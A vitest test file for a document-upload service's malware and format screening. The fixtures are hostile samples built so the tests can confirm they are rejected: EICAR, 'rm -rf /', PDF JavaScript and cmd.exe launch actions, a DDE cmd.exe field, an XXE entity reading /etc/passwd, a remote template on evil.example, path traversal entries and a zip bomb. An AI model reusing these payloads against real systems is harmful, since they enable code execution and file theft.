import { readdir } from 'node:fs/promises';
import JSZip from 'jszip';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { createHash } from 'node:crypto';
import { SecurityWorker } from '../src/security/worker.js';
import { ClamdClient } from '../src/security/clamd.js';
import { inspectPdf, inspectZipContainer, preflight } from '../src/security/formatChecks.js';
import type { DocumentRecord } from '../src/types.js';
import { logger } from '../src/util/logger.js';
import { proposalDocx, proposalPdf, proposalText } from './helpers/fixtures.js';
import { eicar } from './helpers/fakeClamd.js';
import { createHarness, SESSION_A, USER_A_ID, type Harness } from './helpers/harness.js';
import { fullAnalysisLLM } from './helpers/scriptedLlm.js';

const LIMITS = { maxUnzippedBytes: 200 * 1024 * 1024, maxZipRatio: 100, maxZipEntries: 2000, maxNesting: 1 };

let h: Harness;
beforeAll(async () => {
  h = await createHarness(fullAnalysisLLM());
});
afterAll(async () => h.cleanup());

const upload = (client: ReturnType<Harness['client']>, name: string, content: Buffer | string, workspace = 'analyze') =>
  client.post('/api/documents').field('workspace', workspace).attach('files', Buffer.isBuffer(content) ? content : Buffer.from(content, 'latin1'), name);

async function docxWith(mutate: (zip: JSZip) => void | Promise<void>): Promise<Buffer> {
  const zip = await JSZip.loadAsync(await proposalDocx());
  await mutate(zip);
  return zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
}

const minimalPdf = (catalogExtra: string, trailerExtra = '') =>
  `%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R ${catalogExtra} >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>\nendobj\ntrailer\n<< /Root 1 0 R ${trailerExtra} >>\n%%EOF\n`;

describe('antivirus engine (clamd INSTREAM)', () => {
  it('blocks the EICAR test file, never stores, extracts, indexes or serves it', async () => {
    const client = h.client('A');
    const res = await upload(client, 'eicar.txt', eicar()).expect(422);
    const result = res.body.results[0];
    expect(result.error.code).toBe('FILE_BLOCKED');
    expect(result.error.message).toMatch(/menace détectée/);
    expect(result.security).toMatchObject({ scanStatus: 'infected', threatName: 'Eicar-Test-Signature', scanEngine: 'ClamAV', scanEngineVersion: '1.5.4', signatureVersion: '27850 (Thu Dec  3 09:00:00 2026)', processingStatus: 'failed' });
    const id = result.security.id;
    expect(h.store.listDocuments(SESSION_A).some((d) => d.id === id)).toBe(false);
    await client.get(`/api/documents/${id}`).expect(423);
    await client.get(`/api/documents/${id}/original`).expect(423);
    await client.post('/api/chat').send({ question: 'Que contient ce fichier ?', documentIds: [id] }).expect(423);
    expect((await client.get('/api/documents').expect(200)).body.documents.some((d: { id: string }) => d.id === id)).toBe(false);
    expect((await client.get('/api/documents/security').expect(200)).body.documents[0]).toMatchObject({ id, scanStatus: 'infected' });
    expect(await readdir(h.config.security.quarantineDir)).toHaveLength(0);
  });

  it('refuses a known infected fingerprint immediately, without rescanning', async () => {
    const before = h.clamd!.scans;
    const res = await upload(h.client('B'), 'copie.txt', eicar()).expect(422);
    expect(res.body.results[0].security).toMatchObject({ scanStatus: 'infected', threatName: 'Eicar-Test-Signature' });
    expect(h.clamd!.scans).toBe(before);
  });

  it('accepts a clean file and records the full analysis trace and metadata', async () => {
    const buffer = Buffer.from(proposalText(), 'utf8');
    const res = await upload(h.client('A'), 'proposition.txt', buffer).expect(201);
    const row = h.platform.security.documents.byId(res.body.results[0].document.id)!;
    expect(row).toMatchObject({
      user_id: USER_A_ID,
      workspace_id: 'analyze',
      source_type: 'upload',
      original_filename: 'proposition.txt',
      file_extension: 'txt',
      mime_detected: 'text/plain',
      size_bytes: buffer.length,
      sha256: createHash('sha256').update(buffer).digest('hex'),
      scan_status: 'clean',
      scan_engine: 'ClamAV',
      scan_engine_version: '1.5.4',
      processing_status: 'ready',
      language: 'fr',
    });
    expect(row.storage_key).toBe(`store/${SESSION_A}/${row.id}`);
    expect(row.word_count).toBeGreaterThan(50);
    expect(row.scanned_at).not.toBeNull();
    expect(res.body.results[0].security.scanStatus).toBe('clean');
  });

  it('records pasted text as not applicable', async () => {
    const res = await h.client('A').post('/api/documents/text').send({ workspace: 'intelligence', title: 'Notes', text: 'Réunion du 3 mars : budget validé.' }).expect(201);
    expect(h.platform.security.documents.byId(res.body.document.id)).toMatchObject({ source_type: 'pasted', scan_status: 'not_applicable', processing_status: 'ready' });
  });

  it('logs an alert after a burst of infected files for one user', async () => {
    const spy = vi.spyOn(logger, 'error');
    const client = h.client();
    for (let i = 0; i < 3; i++) await upload(client, `virus-${i}.txt`, `${eicar()} ${i}`).expect(422);
    expect(spy.mock.calls.some(([m]) => m === 'security.infected_burst')).toBe(true);
    for (const [, meta] of spy.mock.calls) expect(JSON.stringify(meta ?? {})).not.toContain('EICAR');
    spy.mockRestore();
  });
});

describe('format checks (no execution, no interpretation)', () => {
  it('rejects an executable renamed as PDF and a double extension', async () => {
    const client = h.client('A');
    const exe = await upload(client, 'facture.pdf', Buffer.concat([Buffer.from('MZ\x90\x00\x03', 'latin1'), Buffer.alloc(200)])).expect(422);
    expect(exe.body.results[0].security).toMatchObject({ scanStatus: 'suspicious', threatName: 'DocuHero.Format.DisguisedExecutable' });
    const dbl = await upload(client, 'facture.exe.pdf', await proposalPdf()).expect(422);
    expect(dbl.body.results[0].security.threatName).toBe('DocuHero.Format.DoubleExtension');
    expect(preflight('script.txt', Buffer.from('#!/bin/sh\nrm -rf /'))?.threat).toBe('DocuHero.Format.DisguisedExecutable');
  });

  it('flags PDFs with active content or encryption, accepts a plain PDF', async () => {
    expect(inspectPdf(Buffer.from(minimalPdf('/OpenAction << /S /JavaScript /JS (app.alert(1)) >>'), 'latin1')).threat).toBe('DocuHero.Pdf.JavaScript');
    expect(inspectPdf(Buffer.from(minimalPdf('/OpenAction << /S /J#61vaScript /J#53 (x) >>'), 'latin1')).threat).toBe('DocuHero.Pdf.JavaScript');
    expect(inspectPdf(Buffer.from(minimalPdf('/OpenAction << /S /Launch /F (cmd.exe) >>'), 'latin1')).threat).toBe('DocuHero.Pdf.Launch');
    expect(inspectPdf(Buffer.from(minimalPdf('/Names << /EmbeddedFiles 9 0 R >>'), 'latin1')).threat).toBe('DocuHero.Pdf.EmbeddedFile');
    expect(inspectPdf(Buffer.from(minimalPdf('/AcroForm << /XFA 8 0 R >>'), 'latin1')).threat).toBe('DocuHero.Pdf.XFA');
    expect(inspectPdf(Buffer.from(minimalPdf('/AA << /O 7 0 R >>'), 'latin1')).threat).toBe('DocuHero.Pdf.AutoAction');
    expect(inspectPdf(Buffer.from(minimalPdf('', '/Encrypt 5 0 R'), 'latin1')).threat).toBe('DocuHero.Format.Encrypted');
    expect(inspectPdf(Buffer.from(minimalPdf('/OpenAction [3 0 R /Fit]'), 'latin1')).verdict).toBe('ok');
    expect(inspectPdf(await proposalPdf()).verdict).toBe('ok');
    const res = await upload(h.client('A'), 'actif.pdf', Buffer.from(minimalPdf('/OpenAction << /S /JavaScript /JS (app.alert(1)) >>'), 'latin1')).expect(422);
    expect(res.body.results[0].security.scanStatus).toBe('suspicious');
    expect(res.body.results[0].error.message).toMatch(/JavaScript/);
  });

  it('flags DOCX with macros, OLE objects, external relationships, DDE or XML entities', async () => {
    const cases: Array<[string, (zip: JSZip) => void | Promise<void>, string]> = [
      ['macro', (z) => void z.file('word/vbaProject.bin', 'VBA'), 'DocuHero.Office.Macro'],
      ['ole', (z) => void z.file('word/embeddings/oleObject1.bin', 'OLE'), 'DocuHero.Office.EmbeddedObject'],
      ['activex', (z) => void z.file('word/activeX/activeX1.xml', '<ax/>'), 'DocuHero.Office.ActiveX'],
      [
        'template',
        async (z) => {
          const rels = await z.file('word/_rels/document.xml.rels')!.async('string');
          z.file('word/_rels/document.xml.rels', rels.replace('</Relationships>', '<Relationship Id="rId99" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>'));
        },
        'DocuHero.Office.ExternalRelationship',
      ],
      [
        'dde',
        async (z) => {
          const doc = await z.file('word/document.xml')!.async('string');
          z.file('word/document.xml', doc.replace('<w:body>', '<w:body><w:p><w:r><w:instrText> DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r></w:p>'));
        },
        'DocuHero.Office.DDE',
      ],
      [
        'xxe',
        async (z) => {
          const doc = await z.file('word/document.xml')!.async('string');
          z.file('word/document.xml', doc.replace('<w:document', '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document'));
        },
        'DocuHero.Xml.ExternalEntity',
      ],
    ];
    for (const [name, mutate, threat] of cases) {
      expect(inspectZipContainer(await docxWith(mutate), LIMITS).threat, name).toBe(threat);
    }
    const linked = await docxWith(async (z) => {
      const rels = await z.file('word/_rels/document.xml.rels')!.async('string');
      z.file('word/_rels/document.xml.rels', rels.replace('</Relationships>', '<Relationship Id="rId98" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org" TargetMode="External"/></Relationships>'));
    });
    expect(inspectZipContainer(linked, LIMITS)).toMatchObject({ verdict: 'ok', metadata: { links: 1 } });
    const res = await upload(h.client('A'), 'macro.docx', await docxWith((z) => void z.file('word/vbaProject.bin', 'VBA'))).expect(422);
    expect(res.body.results[0].security.threatName).toBe('DocuHero.Office.Macro');
    await upload(h.client('A'), 'rapport.docm', await proposalDocx()).expect(415);
  });

  it('detects decompression bombs, dangerous entry paths and encrypted entries', async () => {
    const bomb = await docxWith((z) => void z.file('word/media/zeros.bin', Buffer.alloc(30 * 1024 * 1024)));
    expect(bomb.length).toBeLessThan(2 * 1024 * 1024);
    expect(inspectZipContainer(bomb, LIMITS).threat).toBe('DocuHero.Archive.Bomb');
    expect(inspectZipContainer(bomb, { ...LIMITS, maxZipRatio: 100_000, maxUnzippedBytes: 10 * 1024 * 1024 }).threat).toBe('DocuHero.Archive.Bomb');
    const many = await docxWith((z) => {
      for (let i = 0; i < 30; i++) z.file(`word/media/x${i}.txt`, 'x');
    });
    expect(inspectZipContainer(many, { ...LIMITS, maxZipEntries: 20 }).threat).toBe('DocuHero.Archive.TooManyEntries');
    const traversal = await docxWith((z) => void z.file('../../evil.sh', 'echo'));
    expect(inspectZipContainer(traversal, LIMITS).threat).toBe('DocuHero.Archive.PathTraversal');
    const encrypted = await docxWith(() => undefined);
    const central = encrypted.lastIndexOf(Buffer.from([0x50, 0x4b, 0x01, 0x02]));
    encrypted.writeUInt16LE(encrypted.readUInt16LE(central + 8) | 1, central + 8);
    expect(inspectZipContainer(encrypted, LIMITS).threat).toBe('DocuHero.Format.Encrypted');
    const res = await upload(h.client('A'), 'bombe.docx', bomb).expect(422);
    expect(res.body.results[0].security.threatName).toBe('DocuHero.Archive.Bomb');
  });

  it('rejects empty, corrupted, oversized and control-character files with clear messages', async () => {
    const client = h.client('A');
    expect((await upload(client, 'vide.pdf', Buffer.alloc(0)).expect(422)).body.results[0].error.code).toBe('EMPTY_DOCUMENT');
    expect((await upload(client, 'corrompu.pdf', 'ceci n’est pas un pdf').expect(422)).body.results[0].error.code).toBe('CORRUPTED_DOCUMENT');
    await upload(client, 'enorme.txt', Buffer.alloc(h.config.limits.maxFileBytes + 10, 'a')).expect(413);
    const controls = await upload(client, 'bizarre.txt', `Texte ${'\u0001\u0002\u0003'.repeat(40)} fin`).expect(422);
    expect(controls.body.results[0].security.threatName).toBe('DocuHero.Text.ControlCharacters');
    const traversal = await upload(client, '../../../etc/passwd.txt', 'Contenu ordinaire.').expect(201);
    expect(traversal.body.results[0].document.filename).toBe('passwd.txt');
  });
});

describe('fail closed', () => {
  it('blocks files when the daemon hangs, errors or is down, and lets the user retry', async () => {
    const local = await createHarness(fullAnalysisLLM());
    try {
      const security = local.config.security;
      security.clamd!.timeoutMs = 150;
      const client = local.client('A');
      local.clamd!.mode = 'hang';
      const hung = await upload(client, 'lent.txt', proposalText()).expect(422);
      expect(hung.body.results[0].security).toMatchObject({ scanStatus: 'scan_failed', processingStatus: 'uploaded' });
      expect(hung.body.results[0].error.message).toMatch(/Analyse de sécurité impossible/);
      const id = hung.body.results[0].security.id;
      await client.get(`/api/documents/${id}`).expect(423);
      expect(await readdir(security.quarantineDir)).toHaveLength(1);

      local.clamd!.mode = 'error';
      await upload(client, 'erreur.txt', 'autre contenu').expect(422);

      local.clamd!.mode = 'ok';
      const retried = await client.post(`/api/documents/${id}/rescan`).expect(200);
      expect(retried.body.security.scanStatus).toBe('clean');
      expect(retried.body.document.filename).toBe('lent.txt');
      await client.get(`/api/documents/${id}`).expect(200);

      await local.clamd!.stop();
      const down = await upload(client, 'panne.txt', 'encore un contenu').expect(422);
      expect(down.body.results[0].security.scanStatus).toBe('scan_failed');
    } finally {
      await local.cleanup();
    }
  });

  it('keeps files pending, never clean, when no antivirus engine is configured', async () => {
    const local = await createHarness(fullAnalysisLLM(), undefined, {}, { clamd: false });
    try {
      const res = await upload(local.client('A'), 'propre.txt', proposalText()).expect(422);
      expect(res.body.results[0].security).toMatchObject({ scanStatus: 'pending_scan', scanEngine: null });
      expect(res.body.results[0].error.message).toMatch(/aucun moteur antivirus/);
      expect((await local.client('A').get('/api/security/status').expect(200)).body.antivirus).toBe('not_configured');
      const suspicious = await upload(local.client('A'), 'macro.docx', await docxWith((z) => void z.file('word/vbaProject.bin', 'VBA'))).expect(422);
      expect(suspicious.body.results[0].security.scanStatus).toBe('suspicious');
      expect(local.platform.security.documents.listByUser(local.owner(SESSION_A).userId).some((r) => r.scan_status === 'clean')).toBe(false);
    } finally {
      await local.cleanup();
    }
  });
});

describe('existing anonymous data', () => {
  it('is neither exposed nor deleted, can be claimed explicitly, then is rescanned before use', async () => {
    const legacy = 'f'.repeat(48);
    const buffer = Buffer.from('Ancienne note : la réunion est fixée au 12 mai.', 'utf8');
    const doc: DocumentRecord = {
      id: 'aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee', sessionId: legacy, workspace: 'analyze', layout: 'structured', filename: 'ancienne.txt', ext: 'txt', mime: 'text/plain', size: buffer.length,
      sha256: createHash('sha256').update(buffer).digest('hex'), uploadedAt: new Date().toISOString(), pageCount: 1, headings: [], blocks: [{ id: 'b0', index: 0, type: 'paragraph', text: buffer.toString('utf8') }],
      metadata: { ocrUsed: false, ocrPages: [], wordCount: 9, charCount: buffer.length, warnings: [] }, index: { status: 'pending' },
    };
    await h.store.addDocument(doc, buffer);
    const stranger = h.client('B');
    await stranger.get(`/api/documents/${doc.id}`).expect(404);
    expect((await stranger.get('/api/account/legacy').expect(200)).body.available).toBe(false);

    const owner = h.anonymous().set('Cookie', `dh_session=${h.tokens.A}; da_sid=${legacy}`);
    expect((await owner.get('/api/account/legacy').expect(200)).body).toMatchObject({ available: true, documents: 1 });
    expect((await owner.post('/api/account/claim-legacy').expect(200)).body).toMatchObject({ documents: 1 });
    await h.client('A').get(`/api/documents/${doc.id}`).expect(423);
    expect(h.platform.security.documents.byId(doc.id)).toMatchObject({ user_id: USER_A_ID, scan_status: 'pending_scan' });

    const worker = new SecurityWorker(h.deps, h.platform.auth.sessions);
    expect((await worker.tick()).scanned).toBeGreaterThanOrEqual(1);
    expect(h.platform.security.documents.byId(doc.id)?.scan_status).toBe('clean');
    const opened = await h.client('A').get(`/api/documents/${doc.id}`).expect(200);
    expect(opened.body.document.blocks[0].text).toContain('12 mai');
  });
});

const realPort = Number(process.env.CLAMD_TEST_PORT ?? 0);
describe.skipIf(!realPort)('real ClamAV daemon (CLAMD_TEST_PORT)', () => {
  it('detects EICAR and accepts a clean document', async () => {
    const client = new ClamdClient({ host: '127.0.0.1', port: realPort, timeoutMs: 10_000, retries: 0, maxStreamBytes: 25 * 1024 * 1024 });
    const version = await client.version();
    expect(version.engine).toBe('ClamAV');
    const infected = await client.scan(Buffer.from(eicar(), 'latin1'));
    expect(infected.status).toBe('infected');
    expect(await client.scan(await proposalPdf())).toEqual({ status: 'clean' });
  });

  it('runs the whole HTTP import chain against the real daemon', async () => {
    const real = await createHarness(fullAnalysisLLM(), undefined, {}, { clamd: false });
    real.config.security.clamd = { host: '127.0.0.1', port: realPort, timeoutMs: 10_000, retries: 0, maxStreamBytes: 25 * 1024 * 1024 };
    const { SecurityScanner } = await import('../src/security/scanner.js');
    (real.platform.security as { scanner: unknown }).scanner = new SecurityScanner(real.config.security);
    try {
      const blocked = await upload(real.client('A'), 'eicar.txt', eicar()).expect(422);
      expect(blocked.body.results[0].security.scanStatus).toBe('infected');
      expect(blocked.body.results[0].security.threatName).toMatch(/Eicar/i);
      const ok = await upload(real.client('A'), 'proposition.pdf', await proposalPdf()).expect(201);
      expect(ok.body.results[0].security).toMatchObject({ scanStatus: 'clean', scanEngine: 'ClamAV' });
    } finally {
      await real.cleanup();
    }
  });
});
